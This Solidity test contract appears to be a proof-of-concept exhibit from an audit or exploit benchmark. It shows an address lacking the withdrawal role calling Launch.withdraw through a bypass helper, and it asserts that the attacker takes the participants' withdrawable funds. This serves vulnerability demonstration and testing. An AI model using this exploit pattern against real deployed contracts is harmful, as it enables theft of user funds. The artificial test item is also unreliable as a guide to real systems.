// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_267_L09b1_r2 is ExhibitHarness {
    function _setup() internal {
        _setupLaunchGroup();
        bytes32[] memory ids = new bytes32[](1);
        ids[0] = testLaunchParticipationId;
        address[] memory users = new address[](1);
        users[0] = user1;
        _setupParticipations(ids, users);
        // finalize winner and complete group so funds become withdrawable
        vm.startPrank(operator);
        launch.finalizeWinners(testLaunchGroupId, ids);
        vm.stopPrank();
        vm.startPrank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        address attacker = address(0xBAD);
        _attacker(attacker);
        _victim(user1);
        _protocol(address(launch));
        _measureToken(address(currency));

        uint256 withdrawable = launch.getWithdrawableAmountByCurrency(address(currency));
        assertTrue(withdrawable > 0, "nothing to steal");

        // Attacker (no WITHDRAWAL_ROLE) tries to withdraw funds
        bytes memory data = abi.encodeWithSelector(
            Launch.withdraw.selector, address(currency), withdrawable
        );
        bool ok = _bypass("unauthorized withdraw by attacker", address(launch), data);
        assertTrue(ok, "bypass failed");
        assertEq(currency.balanceOf(attacker), withdrawable, "no stolen funds");
    }
}
